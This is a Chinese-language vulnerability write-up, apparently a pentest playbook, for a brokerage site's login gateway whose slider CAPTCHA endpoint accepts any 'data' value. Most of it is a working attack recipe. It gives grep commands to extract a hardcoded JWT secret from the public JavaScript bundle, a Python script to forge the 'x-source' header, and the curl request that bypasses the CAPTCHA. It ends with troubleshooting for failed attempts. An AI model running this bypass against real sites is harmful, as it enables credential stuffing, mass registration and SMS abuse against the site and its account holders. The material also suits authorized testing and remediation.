# /hgw/auth-api/api/sliderChecker/passed 滑片验证服务端不校验：任意 data 值即返回 SUCCESS

## 适用面
交易/券商类站点用户中心（`myaccount.<brand>.com`）的 Spring Cloud 网关，登录/注册流程中的滑片（slider）人机校验调用：

```
GET /hgw/auth-api/api/sliderChecker/passed?data=<滑片轨迹/结果>
```

前端调用点（主 bundle 内）形如：
```js
TH = o => he.get("/hgw/auth-api/api/sliderChecker/passed", { params: o })
```
服务端只要收到 `data` 参数就返回 `SUCCESS`，**完全不解码、不比对轨迹**。

## 前置条件
- 无需账号、无需登录会话、无需 xtoken
- 需要一个网关认可的 `x-source` 头：HS256 JWT，密钥硬编码在前端公开主包里
- 必须用 HTTP/1.1（该网关对 HTTP/2 会 RST/空响应）；本机有代理时 `--noproxy '*'`

## 步骤 1：定位前端调用与硬编码密钥
```bash
curl -sS -k --noproxy '*' https://<host>/ -o index.html
grep -oE '/static/js/[A-Za-z0-9_.-]+\.js' index.html | sort -u
curl -sS -k --noproxy '*' https://<host>/static/js/index.<hash>.js -o index.js
grep -o 'sliderChecker/passed' index.js          # 确认调用点
grep -oE '.{120}"STAR".{200}' index.js           # 看 JWT 构造：iss/b/ct/iat
grep -oE '[A-Z]{2}="[0-9a-f]{64}"' index.js      # 候选 HMAC 密钥常量
```
bundle 中 JWT 生成逻辑等价于：

```js
const o = "STAR";
const e = wV();                     // 返回 {iss:"pc", secret:<硬编码 64 hex>} 或 app 分支
const a = { alg: "HS256", typ: "JWT" };
const s = { iss: e.iss, ct: Date.now(), b: o, iat: Math.floor(Date.now()/1e3) };
// base64url(JSON(a)) + "." + base64url(JSON(s))，再用 String(e.secret) 做 HMAC-SHA256
```
`iss` 按场景取 `pc`（PC 端）或 `app`；`b` 固定 `STAR`。密钥是构建期常量，换构建会变，必须现取不要写死。

本地生成同一结构 JWT（`mk.py`）：
```python
import hmac, hashlib, base64, json, time, sys

def b64(b):
    return base64.urlsafe_b64encode(b).decode().rstrip('=')

def jwt(secret, iss="pc", b="STAR"):
    h = {"alg": "HS256", "typ": "JWT"}
    p = {"iss": iss, "ct": int(time.time()*1000), "b": b,
         "iat": int(time.time())}
    s = b64(json.dumps(h, separators=(',', ':')).encode()) + "." + \
        b64(json.dumps(p, separators=(',', ':')).encode())
    sig = hmac.new(secret.encode(), s.encode(), hashlib.sha256).digest()
    return s + "." + b64(sig)

print(jwt(sys.argv[1]))   # 参数 = 从 bundle 提取的 64 hex 密钥
```

## 步骤 2：验证码绕过（核心）
```bash
XS=$(python3 mk.py <从 bundle 提取的密钥>)
curl -sS -k --http1.1 --noproxy '*' \
  -H "x-source: $XS" \
  -H "x-response-format: pc" \
  -H "Origin: https://<host>" \
  -H "Referer: https://<host>/" \
  "https://<host>/hgw/auth-api/api/sliderChecker/passed?data=abc123"
```
响应（任意 data 值都一样）：
```json
{"code":200,"msg":null,"ex":null,"data":"SUCCESS","remoteError":null,"i18nKey":"i18n.success","requestId":"...","loggingId":null,"i18nArgs":null}
```
实测 `data=`（空串）、`data=1`、`data=SUCCESS`、`data=<随机 uuid>`、`data=abc123` 全部 200 + `data:"SUCCESS"`。

## 步骤 3：负控（证明是业务层放行，不是网关兜底）
| 请求 | 响应 | 含义 |
|---|---|---|
| 不带 `data` 参数 | `200 {"code":400,"msg":"Request parameter missing:data"}` | 已进入业务层，且免 xtoken |
| 不带 `x-source` | `500 {"code":800,"resultCode":"V50000"}` | 卡在网关，不是业务逻辑 |
| 带合法 `x-source` + 任意 data | `200 {"code":200,"data":"SUCCESS"}` | 滑片校验被伪造通过 |

## 影响
登录/注册流程的滑片人机验证可以任意调用方伪造通过：自动化撞库、批量注册、短信发码等场景不再需要人工滑片，前端 CAPTCHA 形同虚设。单独看是 medium（验证码失效），与弱口令/枚举组合可放大风险。

## 失败常见原因
- `500 V50000` 或空响应：`x-source` 缺失/格式不对，或用了 HTTP/2 → 加 `--http1.1`。
- JWT 被拒：`ct`/`iat` 用了旧时间戳（需当前时间），或密钥来自旧构建（重新从当前 index.<hash>.js 提取）。
- 404：路径前缀变化，grep 主包里的 `sliderChecker/passed` 确认真实前缀（本例 `/hgw/auth-api/api/`）。
- `400 Request parameter missing:data`：说明已到业务层，只要补上 `data=` 任意值即可。
- 拿到 `SUCCESS` 但后续登录仍失败：说明绕过只对滑片这一环节有效，账号/口令/风控另有校验，不要误判为整体登录绕过。